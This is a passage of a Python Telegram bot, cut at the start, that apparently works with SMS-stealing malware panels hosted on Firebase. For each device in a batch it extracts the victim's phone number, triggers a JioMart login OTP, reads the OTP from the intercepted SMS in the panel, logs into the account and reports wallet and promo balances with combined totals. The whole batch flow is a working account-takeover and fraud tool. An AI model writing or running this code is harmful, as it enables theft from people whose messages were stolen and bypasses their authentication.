        f"⭐ Promo Cash: ₹{code(fmt_amt(promo))}"
    )


def multi_device_fail_card(
    idx: int,
    total_count: int,
    url: str,
    dev_id: str,
    reason: str,
    phone: Optional[str] = None,
    otp: Optional[str] = None,
) -> str:
    lines = [
        f"❌ <b>[{idx}/{total_count}] Device Failed</b> ⚠️",
        "━━━━━━━━━━━━━━━━━━━━━━",
        f"🌐 Panel: {code(url)}",
        f"🏷️ Device: {code(dev_id)}",
    ]
    if phone:
        lines.append(f"📱 Number: {code(phone)}")
    if otp:
        lines.append(f"🔑 OTP: {code(otp)}")
    lines.extend([
        "━━━━━━━━━━━━━━━━━━━━━━",
        f"🛑 Reason: <i>{esc(reason)}</i>",
    ])
    return "\n".join(lines)


def multi_summary_card(
    total_count: int,
    success_count: int,
    fail_count: int,
    aborted: bool,
    sum_total: float,
    sum_wallet: float,
    sum_promo: float,
    elapsed_secs: float,
) -> str:
    header = "🛑 <b>Batch Scan Aborted</b>" if aborted else "🏁 <b>Batch Scan Complete</b> ✨"
    return (
        f"{header}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📊 Scanned: {code(total_count)}  |  ✅ Success: {code(success_count)}  |  ❌ Failed: {code(fail_count)}\n"
        f"⏰ Time: {code(f'{elapsed_secs:.1f}s')}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🤑 Combined Total: ₹{code(fmt_amt(sum_total))}\n"
        f"💸 Combined Wallet: ₹{code(fmt_amt(sum_wallet))}\n"
        f"📦 Combined Promo: ₹{code(fmt_amt(sum_promo))}"
    )


# ═══════════════════════════════════════════════════════════════
# 6. Per-User State & Telegram Handlers
# ═══════════════════════════════════════════════════════════════
@dataclass
class UserState:
    step: str = "idle"  # idle | single_wait_number | single_wait_otp | multi_wait_input | multi_running
    last_mode: str = "single"
    jm_session: Optional[requests.Session] = None
    mobile: Optional[str] = None
    request_id: Optional[str] = None
    abort_event: Optional[asyncio.Event] = None
    batch_task: Optional[asyncio.Task] = None

    def reset_single_data(self) -> None:
        if self.jm_session is not None:
            try:
                self.jm_session.close()
            except Exception:
                pass
        self.jm_session = None
        self.mobile = None
        self.request_id = None


_USERS: dict[int, UserState] = {}


def get_user(user_id: int) -> UserState:
    if user_id not in _USERS:
        _USERS[user_id] = UserState()
    return _USERS[user_id]


async def safe_send(
    context: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    text: str,
    reply_markup=None,
) -> Optional[Message]:
    rendered = apply_premium_emojis(text)
    for attempt in range(2):
        try:
            return await context.bot.send_message(
                chat_id=chat_id,
                text=rendered,
                parse_mode=ParseMode.HTML,
                reply_markup=reply_markup,
                disable_web_page_preview=True,
            )
        except RetryAfter as e:
            if attempt == 0:
                await asyncio.sleep(float(e.retry_after) + 0.5)
                continue
        except Exception as exc:
            logger.warning("safe_send failed: %s", exc)
            return None
    return None


async def safe_edit(
    msg: Optional[Message],
    text: str,
    reply_markup=None,
) -> None:
    if msg is None:
        return
    rendered = apply_premium_emojis(text)
    try:
        await msg.edit_text(
            text=rendered,
            parse_mode=ParseMode.HTML,
            reply_markup=reply_markup,
            disable_web_page_preview=True,
        )
    except BadRequest as e:
        if "message is not modified" in str(e).lower():
            return
        logger.debug("safe_edit BadRequest: %s", e)
    except RetryAfter as e:
        await asyncio.sleep(float(e.retry_after) + 0.5)
        try:
            await msg.edit_text(
                text=rendered,
                parse_mode=ParseMode.HTML,
                reply_markup=reply_markup,
                disable_web_page_preview=True,
            )
        except Exception:
            pass
    except Exception as exc:
        logger.debug("safe_edit failed: %s", exc)


async def trigger_abort(st: UserState) -> bool:
    was_running = st.step == "multi_running"
    if st.abort_event and not st.abort_event.is_set():
        st.abort_event.set()
    if not was_running:
        st.step = "idle"
        st.reset_single_data()
    return was_running


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not user or not update.message:
        return
    st = get_user(user.id)
    if st.step == "multi_running":
        await safe_send(
            context,
            update.effective_chat.id,
            "⚠️ <b>A batch scan is currently running.</b>\n"
            "Please abort it first before returning to the main menu.",
            reply_markup=running_abort_kb(),
        )
        return

    st.step = "idle"
    st.reset_single_data()
    await safe_send(
        context,
        update.effective_chat.id,
        welcome_text(user.first_name),
        reply_markup=main_menu_kb(),
    )


async def cmd_help(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.effective_chat:
        return
    await safe_send(
        context,
        update.effective_chat.id,
        help_text(),
        reply_markup=main_menu_kb(),
    )


async def cmd_cancel(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not user or not update.effective_chat:
        return
    st = get_user(user.id)
    if st.step == "idle":
        await safe_send(
            context,
            update.effective_chat.id,
            "ℹ️ Nothing active to cancel. Choose a mode below:",
            reply_markup=main_menu_kb(),
        )
        return

    was_running = await trigger_abort(st)
    if was_running:
        await safe_send(
            context,
            update.effective_chat.id,
            "🛑 <b>Abort signal sent!</b> Stopping active tasks...",
        )
    else:
        await safe_send(
            context,
            update.effective_chat.id,
            "🛑 <b>Cancelled!</b>\nWhat would you like to do next?",
            reply_markup=post_scan_kb(st.last_mode),
        )


async def on_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    query = update.callback_query
    if not query or not query.data or not update.effective_user:
        return
    await query.answer()

    user = update.effective_user
    chat_id = query.message.chat_id
    st = get_user(user.id)
    data = query.data

    if data == CB_ABORT:
        was_running = await trigger_abort(st)
        if was_running:
            await safe_edit(
                query.message,
                "🛑 <b>Aborting scan...</b> Please wait a moment for active requests to stop.",
            )
        else:
            await safe_edit(
                query.message,
                "🛑 <b>Action Aborted.</b>\nChoose an option below:",
                reply_markup=post_scan_kb(st.last_mode),
            )
        return

    if st.step == "multi_running":
        await safe_send(
            context,
            chat_id,
            "⚠️ <b>A batch scan is still running.</b>\nAbort it first to switch modes.",
            reply_markup=running_abort_kb(),
        )
        return

    if data == CB_MENU:
        st.step = "idle"
        st.reset_single_data()
        await safe_edit(
            query.message,
            welcome_text(user.first_name),
            reply_markup=main_menu_kb(),
        )
        return

    if data == CB_HELP:
        await safe_edit(
            query.message,
            help_text(),
            reply_markup=main_menu_kb(),
        )
        return

    if data == CB_SINGLE_START or data == f"{CB_RETRY_SAME}:single":
        st.reset_single_data()
        st.step = "single_wait_number"
        st.last_mode = "single"
        await safe_edit(
            query.message,
            single_prompt_number_text(),
            reply_markup=input_wait_kb(),
        )
        return

    if data == CB_MULTI_START or data == f"{CB_RETRY_SAME}:multi":
        st.reset_single_data()
        st.step = "multi_wait_input"
        st.last_mode = "multi"
        await safe_edit(
            query.message,
            multi_prompt_text(),
            reply_markup=input_wait_kb(),
        )
        return

    if data == CB_CHANGE_NUM:
        st.reset_single_data()
        st.step = "single_wait_number"
        st.last_mode = "single"
        await safe_edit(
            query.message,
            single_prompt_number_text(),
            reply_markup=input_wait_kb(),
        )
        return

    if data == CB_RESEND_OTP:
        if not st.mobile:
            st.step = "single_wait_number"
            await safe_edit(
                query.message,
                "⚠️ Session expired. Please enter the mobile number again:",
                reply_markup=input_wait_kb(),
            )
            return

        await safe_edit(query.message, f"⏳ Resending OTP to {code(st.mobile)}...")
        st.jm_session = new_jm_session()
        res = await jm_send_otp(st.jm_session, st.mobile)
        if not res.ok or not res.request_id:
            err = res.error or "Failed to send OTP."
            st.step = "idle"
            st.reset_single_data()
            await safe_edit(
                query.message,
                f"❌ <b>OTP Resend Failed</b>\n\n🚫 <i>{esc(err)}</i>",
                reply_markup=post_scan_kb("single"),
            )
            return

        st.request_id = res.request_id
        st.step = "single_wait_otp"
        await safe_edit(
            query.message,
            single_prompt_otp_text(st.mobile, resent=True),
            reply_markup=single_otp_kb(),
        )
        return


async def on_text_message(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not update.effective_user or not update.message.text:
        return

    user = update.effective_user
    chat_id = update.effective_chat.id
    text = update.message.text.strip()
    st = get_user(user.id)

    if st.step == "multi_running":
        await safe_send(
            context,
            chat_id,
            "⏳ <b>Batch scan in progress...</b>\nUse the button below to abort if needed.",
            reply_markup=running_abort_kb(),
        )
        return

    if st.step == "idle":
        pair_check = parse_firebase_pairs(text)
        if pair_check.pairs:
            st.last_mode = "multi"
            await _start_batch_scan(context, chat_id, st, pair_check.pairs, pair_check.skipped_lines)
            return
        mob, _ = parse_mobile(text)
        if mob:
            st.last_mode = "single"
            await _handle_single_number(context, chat_id, st, text)
            return
        await safe_send(
            context,
            chat_id,
            "👋 Please choose a mode below (or paste a 10-digit number / Firebase URL+Device ID pair):",
            reply_markup=main_menu_kb(),
        )
        return

    if st.step == "single_wait_number":
        await _handle_single_number(context, chat_id, st, text)
        return

    if st.step == "single_wait_otp":
        await _handle_single_otp(context, chat_id, st, text)
        return

    if st.step == "multi_wait_input":
        await _handle_multi_input(context, chat_id, st, text)
        return


async def on_document_message(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not update.effective_user or not update.message.document:
        return

    user = update.effective_user
    chat_id = update.effective_chat.id
    doc = update.message.document
    st = get_user(user.id)

    if st.step == "multi_running":
        await safe_send(
            context,
            chat_id,
            "⏳ <b>Batch scan in progress...</b>\nAbort it first before uploading a new file.",
            reply_markup=running_abort_kb(),
        )
        return

    if doc.file_size and doc.file_size > 512 * 1024:
        await safe_send(
            context,
            chat_id,
            "❌ File is too large (max 512 KB). Please upload a smaller <code>.txt</code> file.",
            reply_markup=input_wait_kb(),
        )
        return

    try:
        tg_file = await doc.get_file()
        raw_bytes = await tg_file.download_as_bytearray()
        content = raw_bytes.decode("utf-8", errors="replace")
    except Exception as exc:
        await safe_send(
            context,
            chat_id,
            f"❌ Could not read file: <i>{esc(exc)}</i>",
            reply_markup=input_wait_kb(),
        )
        return

    st.last_mode = "multi"
    await _handle_multi_input(context, chat_id, st, content)


async def _handle_single_number(
    context: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    st: UserState,
    raw_text: str,
) -> None:
    mobile, err = parse_mobile(raw_text)
    if err or not mobile:
        await safe_send(
            context,
            chat_id,
            f"⚠️ <b>Invalid Mobile Number</b>\n{err}",
            reply_markup=input_wait_kb(),
        )
        return

    status_msg = await safe_send(
        context,
        chat_id,
        f"⏳ Sending JioMart OTP to {code(mobile)}...",
    )

    st.reset_single_data()
    st.mobile = mobile
    st.jm_session = new_jm_session()
    res = await jm_send_otp(st.jm_session, mobile)

    if not res.ok or not res.request_id:
        err_msg = res.error or "JioMart send-OTP failed."
        st.step = "idle"
        st.reset_single_data()
        await safe_edit(
            status_msg,
            f"❌ <b>Failed to Send OTP</b>\n"
            f"📱 Number: {code(mobile)}\n"
            f"🚫 Reason: <i>{esc(err_msg)}</i>",
            reply_markup=post_scan_kb("single"),
        )
        return

    st.request_id = res.request_id
    st.step = "single_wait_otp"
    await safe_edit(
        status_msg,
        single_prompt_otp_text(mobile),
        reply_markup=single_otp_kb(),
    )


async def _handle_single_otp(
    context: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    st: UserState,
    raw_text: str,
) -> None:
    otp, err = parse_otp(raw_text)
    if err or not otp:
        await safe_send(
            context,
            chat_id,
            f"⚠️ <b>Invalid OTP</b>\n{err}",
            reply_markup=single_otp_kb(),
        )
        return

    if not st.jm_session or not st.request_id or not st.mobile:
        st.step = "single_wait_number"
        st.reset_single_data()
        await safe_send(
            context,
            chat_id,
            "⚠️ Session expired. Please enter the mobile number again:",
            reply_markup=input_wait_kb(),
        )
        return

    status_msg = await safe_send(
        context,
        chat_id,
        f"🔐 Verifying OTP {code(otp)} for {code(st.mobile)}...",
    )

    vres = await jm_verify_otp(st.jm_session, otp, st.request_id)
    if not vres.ok or not vres.jwt:
        err_msg = vres.error or "OTP verification failed."
        if vres.can_retry_otp:
            await safe_edit(
                status_msg,
                f"❌ <b>OTP Rejected</b>\n"
                f"🚫 <i>{esc(err_msg)}</i>\n\n"
                f"🔐 Please re-enter the correct OTP, or tap <b>Resend OTP</b>:",
                reply_markup=single_otp_kb(),
            )
            return

        mobile = st.mobile
        st.step = "idle"
        st.reset_single_data()
        await safe_edit(
            status_msg,
            f"❌ <b>Verification Failed</b>\n"
            f"📱 Number: {code(mobile)}\n"
            f"🚫 Reason: <i>{esc(err_msg)}</i>",
            reply_markup=post_scan_kb("single"),
        )
        return

    await safe_edit(
        status_msg,
        f"💰 Fetching JioMart wallet balance for {code(st.mobile)}...",
    )

    bres = await jm_fetch_balance(st.jm_session, vres.jwt)
    mobile = st.mobile
    st.step = "idle"
    st.reset_single_data()

    if not bres.ok:
        await safe_edit(
            status_msg,
            f"❌ <b>Wallet Fetch Failed</b>\n"
            f"📱 Number: {code(mobile)}\n"
            f"🔐 OTP: {code(otp)}\n"
            f"🚫 Reason: <i>{esc(bres.error or 'Unknown error')}</i>",
            reply_markup=post_scan_kb("single"),
        )
        return

    await safe_edit(
        status_msg,
        single_result_card(mobile, otp, bres.wallet, bres.promo, bres.total),
        reply_markup=post_scan_kb("single"),
    )


async def _handle_multi_input(
    context: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    st: UserState,
    raw_text: str,
) -> None:
    parsed = parse_firebase_pairs(raw_text)
    if not parsed.pairs:
        await safe_send(
            context,
            chat_id,
            f"⚠️ <b>No valid Firebase URL + Device ID pairs found.</b>\n\n"
            f"🧩 <b>Expected format:</b>\n"
            f"{code('https://admin-57-82bb2-default-rtdb.firebaseio.com')}\n"
            f"{code('ca67cb81fe3d56a1')}",
            reply_markup=input_wait_kb(),
        )
        return

    pairs = parsed.pairs
    if len(pairs) > MAX_BATCH_SIZE:
        pairs = pairs[:MAX_BATCH_SIZE]
        await safe_send(
            context,
            chat_id,
            f"ℹ️ Batch capped at <b>{MAX_BATCH_SIZE}</b> devices for stability. Processing the first {MAX_BATCH_SIZE}.",
        )

    await _start_batch_scan(context, chat_id, st, pairs, parsed.skipped_lines)


async def _start_batch_scan(
    context: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    st: UserState,
    pairs: list[tuple[str, str]],
    skipped_lines: list[str],
) -> None:
    st.reset_single_data()
    st.step = "multi_running"
    st.last_mode = "multi"
    st.abort_event = asyncio.Event()

    if skipped_lines:
        preview = "\n".join(f"• <code>{esc(x[:60])}</code>" for x in skipped_lines[:5])
        extra = f"\n<i>...and {len(skipped_lines) - 5} more</i>" if len(skipped_lines) > 5 else ""
        await safe_send(
            context,
            chat_id,
            f"⚠️ <b>Skipped {len(skipped_lines)} unrecognized line(s):</b>\n{preview}{extra}",
        )

    st.batch_task = asyncio.create_task(_run_batch(context, chat_id, st, pairs))


async def _run_batch(
    context: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    st: UserState,
    pairs: list[tuple[str, str]],
) -> None:
    t0 = time.monotonic()
    total_count = len(pairs)
    abort_event = st.abort_event
    assert abort_event is not None

    stages: list[str] = ["🕒 Queued"] * total_count
    results: list[dict] = []
    results_lock = asyncio.Lock()

    dash_msg = await safe_send(
        context,
        chat_id,
        _render_dashboard(pairs, stages, total_count),
        reply_markup=running_abort_kb(),
    )

    last_dash_update = 0.0
    dash_lock = asyncio.Lock()

    async def update_dash(force: bool = False) -> None:
        nonlocal last_dash_update
        now = time.monotonic()
        if not force and (now - last_dash_update) < 1.2:
            return
        async with dash_lock:
            now = time.monotonic()
            if not force and (now - last_dash_update) < 1.2:
                return
            last_dash_update = now
            await safe_edit(
                dash_msg,
                _render_dashboard(pairs, stages, total_count),
                reply_markup=None if abort_event.is_set() else running_abort_kb(),
            )

    sem = asyncio.Semaphore(BATCH_CONCURRENCY)

    async def process_one(idx: int, url: str, dev_id: str) -> None:
        pos = idx - 1
        async with sem:
            if abort_event.is_set():
                stages[pos] = "🛑 Aborted"
                return

            stages[pos] = "🔍 Locating device..."
            await update_dash()
            located = await locate_device(url, dev_id, abort_event=abort_event)
            if abort_event.is_set():
                stages[pos] = "🛑 Aborted"
                return

            meta = located["meta"]
            msg_path = located["msg_path"]
            if meta is None:
                stages[pos] = "❌ Not found"
                await update_dash()
                await safe_send(
                    context,
                    chat_id,
                    multi_device_fail_card(
                        idx, total_count, url, dev_id,
                        "Device ID not found in any known panel root.",
                    ),
                )
                async with results_lock:
                    results.append({"ok": False})
                return

            stages[pos] = "📱 Extracting phone..."
            await update_dash()
            phone = await find_phone(url, dev_id, meta)
            if not phone:
                stages[pos] = "❌ No phone"
                await update_dash()
                await safe_send(
                    context,
                    chat_id,
                    multi_device_fail_card(
                        idx, total_count, url, dev_id,
                        "No mobile number found in metadata or SMS logs.",
                    ),
                )
                async with results_lock:
                    results.append({"ok": False})
                return

            msg_path, before_keys = await snapshot_msg_keys(url, dev_id, msg_path)

            stages[pos] = f"⬆️ Sending OTP ({phone})..."
            await update_dash()
            sess = new_jm_session()
            try:
                sres = await jm_send_otp(sess, phone)
                if not sres.ok or not sres.request_id:
                    stages[pos] = "❌ OTP send failed"
                    await update_dash()
                    await safe_send(
                        context,
                        chat_id,
                        multi_device_fail_card(
                            idx, total_count, url, dev_id,
                            sres.error or "JioMart send-OTP returned no request_id.",
                            phone=phone,
                        ),
                    )
                    async with results_lock:
                        results.append({"ok": False})
                    return

                if not msg_path:
                    stages[pos] = "❌ No SMS node"
                    await update_dash()
                    await safe_send(
                        context,
                        chat_id,
                        multi_device_fail_card(
                            idx, total_count, url, dev_id,
                            "Device has no SMS node (not a panel device or offline).",
                            phone=phone,
                        ),
                    )
                    async with results_lock:
                        results.append({"ok": False})
                    return

                stages[pos] = f"🕒 Waiting OTP ({OTP_WAIT_SECS}s)..."
                await update_dash()
                otp = await wait_for_otp(url, msg_path, before_keys, abort_event=abort_event)
                if abort_event.is_set():
                    stages[pos] = "🛑 Aborted"
                    return
                if not otp:
                    stages[pos] = "⏰ OTP timeout"
                    await update_dash()
                    await safe_send(
                        context,
                        chat_id,
                        multi_device_fail_card(
                            idx, total_count, url, dev_id,
                            f"No new JioMart OTP SMS arrived within {OTP_WAIT_SECS}s ({msg_path}).",
                            phone=phone,
                        ),
                    )
                    async with results_lock:
                        results.append({"ok": False})
                    return

                stages[pos] = f"🔑 Verifying {otp}..."
                await update_dash()
                vres = await jm_verify_otp(sess, otp, sres.request_id)
                if not vres.ok or not vres.jwt:
                    stages[pos] = "❌ Verify failed"
                    await update_dash()
                    await safe_send(
                        context,
                        chat_id,
                        multi_device_fail_card(
                            idx, total_count, url, dev_id,
                            vres.error or "JioMart rejected OTP or set no session.",
                            phone=phone,
                            otp=otp,
                        ),
                    )
                    async with results_lock:
                        results.append({"ok": False})
                    return

                stages[pos] = "💸 Fetching wallet..."
                await update_dash()
                bres = await jm_fetch_balance(sess, vres.jwt)
                if not bres.ok:
                    stages[pos] = "❌ Wallet failed"
                    await update_dash()
                    await safe_send(
                        context,
                        chat_id,
                        multi_device_fail_card(
                            idx, total_count, url, dev_id,
                            bres.error or "Failed to fetch wallet balance.",
                            phone=phone,
                            otp=otp,
                        ),
                    )
                    async with results_lock:
                        results.append({"ok": False})
                    return

                stages[pos] = f"✅ ₹{bres.total:g}"
                await update_dash()
                await safe_send(
                    context,
                    chat_id,
                    multi_device_success_card(
                        idx, total_count, url, dev_id, phone, otp,
                        bres.wallet, bres.promo, bres.total,
                    ),
                )
                async with results_lock:
                    results.append({
                        "ok": True,
                        "wallet": bres.wallet,
                        "promo": bres.promo,
                        "total": bres.total,
                    })
            finally:
                try:
                    sess.close()
                except Exception:
                    pass

    try:
        tasks = [
            asyncio.create_task(process_one(idx, url, dev_id))
            for idx, (url, dev_id) in enumerate(pairs, 1)
        ]
        await asyncio.gather(*tasks, return_exceptions=True)
    except Exception as exc:
        logger.exception("Batch scan unexpected error: %s", exc)
    finally:
        aborted = abort_event.is_set()
        elapsed = time.monotonic() - t0

        await safe_edit(
            dash_msg,
            _render_dashboard(pairs, stages, total_count, finished=True, aborted=aborted),
            reply_markup=None,
        )

        success_items = [r for r in results if r.get("ok")]
        fail_count = sum(1 for r in results if not r.get("ok"))
        sum_total = sum(r["total"] for r in success_items)
        sum_wallet = sum(r["wallet"] for r in success_items)
        sum_promo = sum(r["promo"] for r in success_items)

        summary = multi_summary_card(
            total_count=total_count,
            success_count=len(success_items),
            fail_count=fail_count,
            aborted=aborted,
            sum_total=sum_total,
            sum_wallet=sum_wallet,
            sum_promo=sum_promo,
            elapsed_secs=elapsed,
        )
        await safe_send(context, chat_id, summary, reply_markup=post_scan_kb("multi"))

        st.step = "idle"
        st.abort_event = None
        st.batch_task = None


def _render_dashboard(
    pairs: list[tuple[str, str]],
    stages: list[str],
    total_count: int,
    finished: bool = False,
    aborted: bool = False,
) -> str:
    if aborted:
        title = "🛑 <b>Batch Scan Aborted</b>"
    elif finished:
        title = "🏁 <b>Batch Scan Finished</b> ✅"
    else:
        title = f"🚀 <b>Scanning {total_count} Device(s)...</b> ⚡"

    lines = [title, "━━━━━━━━━━━━━━━━━━━━━━"]
    show_limit = 15
    for idx, ((_, dev_id), stage) in enumerate(zip(pairs[:show_limit], stages[:show_limit]), 1):
        lines.append(f"<b>{idx}.</b> {code(dev_id)} — {esc(stage)}")

    if total_count > show_limit:
        done_rest = sum(1 for s in stages[show_limit:] if s.startswith(("✅", "❌", "🛑", "⏰")))
        lines.append(f"<i>...and {total_count - show_limit} more ({done_rest} finished)</i>")

    return "\n".join(lines)


# ═══════════════════════════════════════════════════════════════
# 7. Application Bootstrap
# ═══════════════════════════════════════════════════════════════
async def post_init(application: Application) -> None:
    await application.bot.set_my_commands([
        BotCommand("start", "Open main menu"),
        BotCommand("help", "Show input format & guide"),
        BotCommand("cancel", "Abort active scan or operation"),
    ])
    me = await application.bot.get_me()
    logger.info("Bot started as @%s (id=%s)", me.username, me.id)


async def post_shutdown(application: Application) -> None:
    await fb_close()
    logger.info("Clean shutdown complete.")


async def on_error(update: object, context: ContextTypes.DEFAULT_TYPE) -> None:
    logger.exception("Unhandled exception while processing update: %s", context.error)


def main() -> None:
    if not BOT_TOKEN or ":" not in BOT_TOKEN:
        print("Error: Valid BOT_TOKEN is not configured.", file=sys.stderr)
        sys.exit(1)

    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .concurrent_updates(True)
        .post_init(post_init)
        .post_shutdown(post_shutdown)
        .build()
    )

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_help))
    app.add_handler(CommandHandler("cancel", cmd_cancel))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.add_handler(MessageHandler(filters.Document.TXT, on_document_message))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text_message))
    app.add_error_handler(on_error)

    logger.info("Starting polling...")
    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)


if __name__ == "__main__":
    main()
